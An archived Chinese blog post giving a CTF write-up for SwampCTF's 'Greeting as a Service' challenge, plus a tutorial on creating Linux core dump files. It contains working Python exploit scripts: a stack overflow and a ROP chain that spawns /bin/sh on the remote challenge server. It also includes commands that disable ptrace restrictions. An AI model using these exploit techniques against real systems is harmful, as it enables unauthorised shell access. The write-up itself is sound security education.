---
title: core dump pwn题
author: NEWYM
blog_name: NEWYM
blog_url: https://newym.github.io/
source_url: https://newym.github.io/2025/03/31/Linux%20core%20dump%20pwn%E9%A2%98
published_at: '2025-03-31'
archived_at: '2027-01-02'
category: 03-binary-reverse
tags:
- 随笔
summary: 前言：挺有意思的，打外国的比赛总是能学到一些奇奇怪怪有趣的知识，题中给了一个core的文件，也可以叫做保留进程当前状态的快照文件，通过观察这一瞬时的调试信息，推理程序代码，寻找有用信息进行攻击，也给以后出题提供了新的思路，有点像盲打，但也因此我觉得过于复杂的题就不适合这种出法了，毕竟调试是pwn的命根子了。
license: 版权归原作者所有
content_hash: sha256:05ba4da19d5ed77dfb77d7e1cc647bbfa2f7dacece5a2fa28ef42a4e8bdefe0f
---

> **原文标题**：core dump pwn题
> **作者 / 博客**：NEWYM（[NEWYM](https://newym.github.io/)）
> **原文链接**：<https://newym.github.io/2025/03/31/Linux%20core%20dump%20pwn%E9%A2%98>
> **发布日期**：2025-03-31 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

- **前言：**挺有意思的，打外国的比赛总是能学到一些奇奇怪怪有趣的知识，题中给了一个core的文件，也可以叫做保留进程当前状态的快照文件，通过观察这一瞬时的调试信息，推理程序代码，寻找有用信息进行攻击，也给以后出题提供了新的思路，有点像盲打，但也因此我觉得过于复杂的题就不适合这种出法了，毕竟调试是pwn的命根子了。
- **简述：**Linux core dump（核心转储）是指当一个程序异常终止时（比如由于段错误、非法指令等），操作系统会将该程序的内存内容（包括程序的代码段、数据段、堆栈等信息）以及进程的当前状态（如寄存器的值等）保存到一个文件中。这个文件通常被称为core文件。
- 文章推荐：Linux core dump 详解可以看这个<http://blog.chinaunix.net/uid-21411227-id-1826911.html>

### 做题思路

Swampctf：<https://ctf.swampctf.com/challenges>

###### 题名：Greeting as a Service

###### 描述：A friend of mine set up a greeting as a service server. He gave me a core dump of it to play around with but won’t give me source. Find anything useful?

题目给了一个core文件

- 我们放入到idea中，会发现没有符号表的，以至于连主函数都是很难找到的

![1743426482554](./images/01.webp)

- 这里是主函数，即使你找到主函数的话也无法直接看懂程序，它只是保存这个瞬间的进程的状态文件

![1743426588934](./images/02.webp)

- 利用gdb -c ./文件进行查看调试信息，但是我们无法往后调试，这时候就要大胆的去猜测，我们停留在的这个位置是main函数了，因为我觉得出题人要是不给我们放在main函数，也是够歹毒的了，然后根据远程的回显去判断函数的功能，当然也可以先借助ai分析一下

![1743426809662](./images/03.webp)

- 查看main函数的汇编，根据远程回显，进行大致功能的分析

![1743427197861](./images/04.webp)

- 远程回显

![1743427408532](./images/05.webp)

- 分析：两次打印，一次无限制读入
- 打印函数，盲猜puts，因为没对rsi操作

![1743427928669](./images/06.webp)

- 但是你查看打印内容的时候是没东西的，这个片段是无效的

![1743427972232](./images/07.webp)

![1743428000617](./images/08.webp)

- 其实真实的字符串存在于 0x402004+0x1000 0x402017+0x1000的位置存储的
- 原因：数据段的静态地址（`0x402000`）和动态加载地址（`0x403000`）不一致

![1743428414334](./images/09.webp)

- 读入函数，盲猜gets，因为没对rsi操作

![1743427756868](./images/10.webp)

- 基本功能已经猜测完毕了，那就实操试试吧，很显然程序应该是存在栈溢出的，但我们没法本地调试，我们需要直接对远程进行攻击，先溢出回main函数验证猜想

```python
from tools import *
p=remote("chals.swampctf.com", 40003)
con64()
main=0x4011a3
payload=b'a'*(0xa+0x8)+p64(main)
p.sendlineafter("name?",payload)
p.interactive()
```

- 又重新进行了main函数那么说明了我们猜想的正确，那接下来就进行的rop攻击就行

![1743428623068](./images/11.webp)

- 最终的exp

```
from tools import *
p=remote("chals.swampctf.com", 40003)
con64()
main=0x4011a3
pop_rdi = 0x401194
pop_rsi = 0x401196
pop_rax = 0x401188
pop_rdx = 0x401198
syscall = 0x401190
bss = 0x404060
gets = 0x401070
payload=b'a'*(0xa+0x8)
payload+=p64(pop_rax) + p64(0) + p64(pop_rdi) + p64(bss) + p64(gets)
payload+=p64(pop_rax) + p64(59) + p64(pop_rdi) + p64(bss) + p64(pop_rsi) + p64(0) + p64(pop_rdx) + p64(0) + p64(syscall)

binsh =b"/bin/sh\x00"
p.sendlineafter("name?",payload)
p.sendline(binsh)
p.interactive()
```

### 创造cord文件

- 如果想要自己尝试的话，或者有想要出题的话，可以自己尝试创建，很简单的

1. ##### 查看linux系统中ptrace_scope权限限制

```
cat /proc/sys/kernel/yama/ptrace_scope
```

返回值:

- `0`：允许任何进程调试同用户进程（默认禁用）。
- `1`：仅允许调试子进程（常见默认值）。
- `2`：仅允许 root 调试。
- `3`：完全禁止

##### 2.给ptrace权限

- 临时运行（推荐）

```
echo 0 | sudo tee /proc/sys/kernel/yama/ptrace_scope
```

- 如需永久生效

```
gedit /etc/sysctl.d/10-ptrace.conf(或 gedit /etc/sysctl.conf)
添加
kernel.yama.ptrace_scope = 0
然后执行
sudo sysctl -p
```

- 设置cord文件生成的路径

```
查看
cat /proc/sys/kernel/core_pattern
修改
echo "/tmp/core-%e-%p-%t" | sudo tee /proc/sys/kernel/core_pattern
```

##### 3.生成cord文件

- 运行文件，保持运行
- 找到运行的文件的pid

```
ps -aux | grep '文件名'
```

![1743430237280](./images/12.webp)

- > 生成cord文件

**第一种（推荐）：**

在gdb中找到合适的位置进行生成

```
generate-core-file /tmp/core.12587
```

![1743430835305](./images/13.webp)

生成的cord文件调试，跟我们控制的位置一样

![1743430887795](./images/14.webp)

**第二种:**

```
sudo gcore pid
```

![1743430336723](./images/15.webp)

- 这样你就生成了一个core文件，但这个不太推荐，因为这个进程信息并不是我们控制好的，我们也不知道在哪，还是比较推荐在gdb中调试到自己想要展现的位置然后生成
- 调试cord文件

![1743430533235](./images/16.webp)
